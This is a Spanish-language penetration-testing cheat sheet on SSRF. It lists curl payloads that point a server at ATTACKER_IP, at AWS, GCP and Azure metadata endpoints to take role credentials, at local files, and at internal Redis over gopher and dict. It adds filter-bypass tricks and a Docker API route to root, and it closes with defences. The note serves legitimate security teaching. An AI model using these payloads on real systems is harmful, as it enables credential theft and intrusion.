---
tags: [pentest, web, ssrf, cloud, owasp]
---

# SSRF (Server-Side Request Forgery)

El servidor hace una petición HTTP a una URL controlada por el atacante. Permite llegar a **servicios internos, metadata cloud y archivos locales** a través del `file://`/`gopher://`. Solo en **lab / scope autorizado**.

## Parámetros típicos

```text
?url=http://...    ?image=http://...    ?webhook=...    ?feed=...
?callback=...      ?proxy=...           ?target=...     ?redirect=...
```
Revisa también cabeceras `Host`, `X-Forwarded-For`, `Location` y formatos JSON/XML (webhooks, PDF generators, importadores de URL).

## Pruebas (para qué sirve cada una)

| Comando / payload | Para qué sirve |
|---|---|
| `curl -i 'http://TARGET/fetch?url=http://ATTACKER_IP:8000/probe'` | Confirma **egress saliente**: si recibes la petición en tu servidor, hay SSRF |
| `python3 -m http.server 8000` | Listener HTTP para capturar la petición de prueba |
| `curl -i '.../fetch?url=http://127.0.0.1:80/'` | Accede a servicios en el propio servidor (loopback) |
| `curl -i '.../fetch?url=http://169.254.169.254/latest/meta-data/'` | **AWS IMDSv1**: robo de credenciales del rol EC2 (sin token) |
| `curl -i -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' -X PUT 'http://169.254.169.254/latest/api/token'` | **IMDSv2**: requiere token PUT, bloquea SSRF simple |
| `curl -i '.../fetch?url=http://metadata.google.internal/computeMetadata/v1/' -H 'Metadata-Flavor: Google'` | **GCP** metadata (requiere esa cabecera) |
| `curl -i '.../fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01' -H 'Metadata: true'` | **Azure IMDS** |
| `curl -i '.../fetch?url=file:///etc/passwd'` | Lee archivos locales si el cliente HTTP permite `file://` |
| `curl -i '.../fetch?url=dict://127.0.0.1:6379/CONFIG GET dir'` / `gopher://...` | Habla protocolos no HTTP (Redis, Memcached, SMTP) **solo en lab** |
| `gopherus --exploit redis` | Genera payload `gopher://` para servicios internos en laboratorio |
| `ssrfmap -r request.txt -p url` | Automatiza fuzzing de SSRF a partir de una petición Burp |

## Bypass de filtros comunes (lab)

```text
http://127.0.0.1      → http://[::1], http://127.1, http://0.0.0.0, http://2130706433
http://localhost      → http://LOCALHOST, http://l○calhost, http://127.0.0.1.nip.io
bloqueo de 169.254.169.254 → DNS rebinding (ttl=0 → 127.0.0.1 / metadata)
redirección 302       → http://ATTACKER/redirect.php → Location: http://169.254.169.254/...
```

## Impacto y escalada

1. **Cloud**: IMDSv1 → `AWS_ACCESS_KEY_ID`/`SECRET`/`SESSION_TOKEN` → `aws sts get-caller-identity` → [[18-CLOUD/01 - Cloud Pentesting AWS Azure GCP]].
2. **Servicios internos**: Redis no autenticado, Docker API `:2375`, Elasticsearch `:9200`, admin panels en `127.0.0.1`.
3. **Lectura de archivos**: `file:///etc/passwd`, `/proc/self/environ` (secretos).
4. **Cadena**: SSRF → Docker API → crear contenedor montando `/` → root en el host.

## Defensa

```text
1. Whitelist estricta de dominios/IPs permitidos (mejor que blacklist)
2. IMDSv2 obligatorio (AWS: HttpTokens=required, HttpPutResponseHopLimit=1)
3. Bloquear egress a 169.254.169.254, RFC1918, link-local y metadata de cloud
4. Deshabilitar esquemas file://, gopher://, dict:// en el cliente HTTP
5. No seguir redirecciones automáticamente; validar la IP resuelta (DNS rebinding)
6. Egress firewall / proxy de salida con logging
```

Ver [[18-CLOUD/01 - Cloud Pentesting AWS Azure GCP|Cloud Pentesting]] y [[25-SERVICIOS-VULNERABLES/04 - Bases de Datos y Cache|Redis / Docker API]].
